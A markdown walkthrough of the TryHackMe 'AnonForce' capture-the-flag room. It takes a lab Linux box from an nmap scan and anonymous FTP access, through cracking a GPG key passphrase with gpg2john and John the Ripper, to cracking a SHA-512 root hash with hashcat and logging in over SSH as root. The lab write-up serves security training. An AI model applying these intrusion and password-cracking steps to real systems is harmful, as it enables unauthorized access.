# 🔐 TryHackMe | AnonForce | CTF Walkthrough

> **Objective:** Simulate a real-world attack scenario — exploit misconfigured services to gain unauthorized access to a Linux system, escalate privileges, and capture the root flag.

---

## 🗺️ Attack Overview

| Step | Technique |
|------|-----------|
| 1 | Port Enumeration with Nmap |
| 2 | Anonymous FTP Login |
| 3 | GPG Key Cracking (gpg2john + John) |
| 4 | Hash Cracking (Hashcat) |
| 5 | SSH Root Login |

---

## 🔍 Step 1 — Initial Reconnaissance

```bash
sudo nmap -A 10.48.129.103 -vv
```

| Flag | Meaning |
|------|---------|
| `sudo` | Run with root privileges |
| `nmap` | Network scanning tool |
| `-A` | Aggressive scan (OS, version, scripts, traceroute) |
| `-vv` | Very verbose output |

**Open Ports Found:**

- **Port 21** — FTP (vsftpd 3.0.3) — ⚠️ Anonymous login allowed
- **Port 22** — SSH (OpenSSH 7.2p2)

---

## 📂 Step 2 — Accessing FTP & Getting User Flag

Anonymous login allows access without real credentials:

```bash
ftp 10.48.129.103
# Username: anonymous
# Password: anonymous
```

After logging in, explored directories and found the user flag inside the home directory.

---

## 🔑 Step 3 — Discovering Sensitive Files & Cracking the GPG Key

Found two interesting files inside `/notread`:

```bash
cd /notread
get backup.pgp
get private.asc
```

### What is gpg2john?
`gpg2john` converts GPG-encrypted files into a format that **John the Ripper** can crack.

**Crack the passphrase:**

```bash
gpg2john private.asc > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

**Import the key and decrypt the backup:**

```bash
gpg --import private.asc
gpg --decrypt backup.pgp
```

---

## 💀 Step 4 — Cracking the Root Hash

The decrypted backup contained a **SHA-512** password hash (starts with `$6$`).

```bash
hashcat -m 1800 hashroot /usr/share/wordlists/rockyou.txt
```

---

## 🚀 Step 5 — Root Access via SSH

With the cracked root password:

```bash
ssh root@10.49.157.77
```

List the root directory and capture the final flag! 🎉

---

## ✅ Conclusion

The room was successfully completed by:

- Exploiting **anonymous FTP access**
- **Enumerating** hidden directories
- **Cracking** a GPG-encrypted key with John the Ripper
- **Decrypting** a sensitive backup file to retrieve password hashes
- Using **Hashcat** to crack the SHA-512 root hash
- Gaining **root access** via SSH

---

## 🛠️ Tools Used

- `nmap` — Network scanning
- `ftp` — File Transfer Protocol client
- `gpg2john` — GPG to John format converter
- `john` (John the Ripper) — Password cracker
- `gpg` — GNU Privacy Guard
- `hashcat` — GPU-based hash cracker
- `ssh` — Secure Shell

---

## ⚠️ Disclaimer

> This walkthrough is for **educational purposes only**. All activities were performed on a legal, controlled environment provided by [TryHackMe](https://tryhackme.com). Do not attempt these techniques on systems you do not own or have explicit permission to test.
